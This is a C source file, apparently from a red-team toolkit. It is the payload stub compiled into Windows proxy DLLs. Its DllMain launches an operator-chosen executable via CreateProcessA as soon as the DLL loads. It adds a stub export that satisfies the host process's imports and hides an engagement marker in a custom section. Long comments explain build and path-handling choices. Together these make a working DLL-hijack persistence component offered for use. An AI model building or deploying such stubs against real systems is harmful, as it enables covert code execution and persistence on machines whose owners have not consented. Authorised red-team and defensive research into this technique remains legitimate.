// stub_windows.c is the payload stub BuildWindows (windows.go) compiles into
// every Windows proxy library it builds — never embedded as a prebuilt
// binary, because a payload launcher that shipped as a blob would be the
// one artefact in this tree nobody could audit before it runs on a target.
// Two request-specific values arrive as compiler defines rather than as
// template substitution into this file's text, so the committed source
// never changes between builds:
//
//	RD_PROXY_MARKER_SECTION  the named section the engagement marker goes
//	                         in. A C compilation unit cannot import
//	                         persistwire.ProxyMarkerSection, so
//	                         BuildWindows passes the same string in here
//	                         rather than letting two copies of ".rdmark"
//	                         exist where only one can see the other.
//	RD_PROXY_PAYLOAD         the path DllMain launches on DLL_PROCESS_ATTACH
//	                         (may be empty, meaning "launch nothing").
//
// Both are REQUIRED — deliberately no #ifndef fallback for either, unlike
// RD_PROXY_MARKER below. A fallback here would turn a renamed or
// misspelled -D flag (a wiring bug in compile(), windows.go) into a DLL
// that compiles cleanly, signs, ships, and launches nothing — silently,
// because BuildWindows's self-verification only ever inspects the
// emitted export directory and has no way to observe whether
// CreateProcessA was ever reached at runtime. A compile-time error here
// is the only check available for that wiring that is actually reliable;
// an assertion added to the self-verification step could only ever
// confirm the define's static presence in the binary, which is strictly
// weaker than refusing to compile without it.
#include <windows.h>

#ifndef RD_PROXY_MARKER
#define RD_PROXY_MARKER ""
#endif

// rd_proxy_marker carries the engagement marker in its own section so
// Task 8's scan can recover it without touching this DLL's export or
// import directory at all. An empty marker still gets a (near-empty)
// section rather than none, so "no marker" reads the same way here as it
// does everywhere else in this codebase that carries one: an empty
// string, not an absent field.
//
// `static` + `__attribute__((used))`, not plain external linkage:
// measured against this exact toolchain (zig cc / lld, both
// x86_64-windows-gnu and aarch64-windows-gnu), an externally-linked
// global placed in a custom section via `__attribute__((section(...)))`
// makes clang emit a diagnostic blob into .rdata that embeds this
// translation unit's own absolute compile-time path — the SAME class of
// leak windows.go's compile() doc comment identifies by name
// (`__ubsan_handle_type_mismatch_v1`, UBSan's default-on type-mismatch
// check) for the launcher code below, measured independently for this
// global and fixed locally rather than relied on `-fno-sanitize=undefined`
// alone for: an internal-linkage object's layout is known to the compiler
// at the point it is accessed, which is what removes the need for that
// runtime check here in the first place, external linkage or not. `used`
// is required alongside `static` for an unrelated reason — a `static`
// global nothing in this file references gets dead-stripped, section and
// all, without it (measured: the .rdmark section itself was absent until
// `used` was added).
__attribute__((section(RD_PROXY_MARKER_SECTION), used))
static const char rd_proxy_marker[] = RD_PROXY_MARKER;

// RDProxyStubExport is ModeStub's forward target for every export
// writeDefFile declares: real code for the linker to resolve a .def entry
// to, standing in for a name the host's import table asks for but that no
// genuine library exists to satisfy. Calling it does nothing useful — see
// WantedExport's own doc comment in proxylib.go and design §11 gap 3 for
// why a true phantom cannot do better than that from an import table
// alone.
void RDProxyStubExport(void) {}

// rd_proxy_launch starts RD_PROXY_PAYLOAD and does not wait for it.
//
// THE PAYLOAD IS PASSED AS lpApplicationName, NOT AS AN UNQUOTED COMMAND
// LINE, and that is the final review's Important 7. `payload` arrives
// from a KindWinPath param — a kind created specifically to ALLOW '\',
// '(' and ')', i.e. exactly paths like
// "C:\Program Files (x86)\App\p.exe". Passing such a path as
// lpCommandLine with lpApplicationName = NULL is the documented
// CreateProcess space ambiguity: with no quoting, the loader tries
// "C:\Program.exe" first, then "C:\Program Files (x86)\App\p.exe", so a
// payload under a spaced path can resolve to a DIFFERENT executable —
// a hijack surface this tool would be introducing on someone else's
// host, which is the opposite of what the proxy exists to do.
//
// lpApplicationName takes the path VERBATIM: no search, no space
// splitting, no quoting rules to get subtly wrong. lpCommandLine is then
// NULL, so the child's own argv[0] is supplied by the OS from the image
// path — this launcher passes no arguments, and never did (the previous
// version's cmdline buffer held nothing but the payload path itself).
//
// AND A LONG PATH IS REFUSED, NOT TRUNCATED. The previous version copied
// into a MAX_PATH buffer with lstrcpynA and its comment called that
// "refused by truncation" — but truncation is not a refusal: the proxy
// installs, the truncated path launches nothing, and the only symptom is
// a callback that never arrives, on a host the operator cannot easily
// re-examine. There is no buffer here any more (the literal is passed
// straight through, and a string literal is as long as it is), so the
// only thing left to check is the length itself: a payload longer than
// MAX_PATH-1 is refused outright by returning without launching
// anything. That is still a silent no-launch on the target, but it
// cannot resolve to the WRONG executable, and the length is visible to
// the operator at build time where it can actually be fixed.
static void rd_proxy_launch(void) {
	const char *payload = RD_PROXY_PAYLOAD;
	if (payload[0] == '\0') {
		return;
	}
	if (lstrlenA(payload) >= MAX_PATH) {
		return;
	}

	STARTUPINFOA si;
	PROCESS_INFORMATION pi;
	ZeroMemory(&si, sizeof(si));
	si.cb = sizeof(si);
	ZeroMemory(&pi, sizeof(pi));
	if (CreateProcessA(payload, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
		CloseHandle(pi.hProcess);
		CloseHandle(pi.hThread);
	}
}

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
	if (reason == DLL_PROCESS_ATTACH) {
		rd_proxy_launch();
	}
	return TRUE;
}
